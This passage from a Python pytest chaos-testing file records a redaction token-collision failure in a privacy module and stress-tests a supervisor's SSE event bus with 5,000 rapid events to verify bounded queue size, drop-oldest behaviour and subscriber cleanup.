        record_chaos_failure(
            domain="adversarial_redaction_evasion",
            target="src/privacy.py:BidirectionalRedactor",
            payload=colliding_text,
            failure_type="SURROGATE_COLLISION_STATE_CORRUPTION",
            severity="HIGH",
            error_detail="Pre-existing VAR_* token in input text collided with surrogate token namespace during restore()",
            remediation_recommendation="Escape or namespace pre-existing VAR_* tokens before assigning surrogate identifiers",
        )

    print(f"\n[CHAOS MONKEY NOTICE] Logged {len(pii_leak_bypasses)} adversarial redaction evasion breaks to {FAILURES_LOG_PATH}")
    assert len(pii_leak_bypasses) == 0, f"Adversarial redaction evasion exposed {len(pii_leak_bypasses)} breaks: {pii_leak_bypasses}"


# ==============================================================================
# Domain 5: Supervisor Stress (5,000 Rapid Event Floods on Oficina SSE Bus)
# ==============================================================================


@pytest.mark.anyio
async def test_chaos_supervisor_event_bus_flood(tmp_path: Path) -> None:
    """Flood Oficina SSE event bus with 5,000 rapid event notifications; verify bounded memory consumption (maxsize=1000)."""
    db_file = tmp_path / "chaos_supervisor.db"
    flood_count = 5000
    bounded_maxsize = 1000

    async with Database(db_file) as db:
        supervisor = OficinaSupervisor(db=db)

        # Connect SSE subscriber with bounded buffer
        event_stream = supervisor.stream_events(maxsize=bounded_maxsize)
        initial_frame = await event_stream.asend(None)
        assert "event: connected" in initial_frame, f"Expected initial connection frame, got: {initial_frame}"

        # Retrieve subscriber queue reference
        assert len(supervisor._subscribers) == 1, "Expected exactly 1 registered SSE subscriber queue"
        sub_queue = next(iter(supervisor._subscribers))
        assert sub_queue.maxsize == bounded_maxsize, f"Subscriber queue maxsize must equal {bounded_maxsize}"

        # Rapidly publish 5,000 state transition events
        start_time = time.monotonic()
        for i in range(flood_count):
            event = SupervisorEvent(
                event_type="task_updated",
                task_id=f"flood_task_{i:05d}",
                title=f"Rapid Event Notification {i}",
                state="in_progress",
                details={"burst_index": i, "payload": "x" * 100},
                timestamp=datetime.now(UTC),
            )
            await supervisor.publish_event(event)
        elapsed = time.monotonic() - start_time

        # Verification 1: Queue memory consumption must remain bounded
        current_qsize = sub_queue.qsize()
        assert current_qsize <= bounded_maxsize, f"SSE subscriber queue overflowed maxsize ({current_qsize} > {bounded_maxsize})"
        assert current_qsize == bounded_maxsize, f"SSE subscriber queue should be filled to capacity ({bounded_maxsize}), got {current_qsize}"

        # Verification 2: Throughput performance (5,000 events published rapidly)
        assert elapsed < 5.0, f"Publishing 5,000 events took too long: {elapsed:.2f}s"

        # Verification 3: Subscriber can drain latest events without blocking
        drained_events = 0
        latest_task_ids: list[str] = []
        while not sub_queue.empty():
            item = sub_queue.get_nowait()
            if item is not None:
                drained_events += 1
                latest_task_ids.append(item.task_id)

        assert drained_events == bounded_maxsize, f"Expected {bounded_maxsize} drained events, got {drained_events}"
        # Verify oldest events were dropped (first event in queue should be task ~4000)
        first_retained_task_id = latest_task_ids[0]
        assert first_retained_task_id == f"flood_task_{flood_count - bounded_maxsize:05d}", f"Oldest events must be dropped first on overflow. Expected flood_task_{flood_count - bounded_maxsize:05d}, got {first_retained_task_id}"

        # Cleanup generator
        await event_stream.aclose()
        assert len(supervisor._subscribers) == 0, "Subscriber queue should be discarded on generator close"
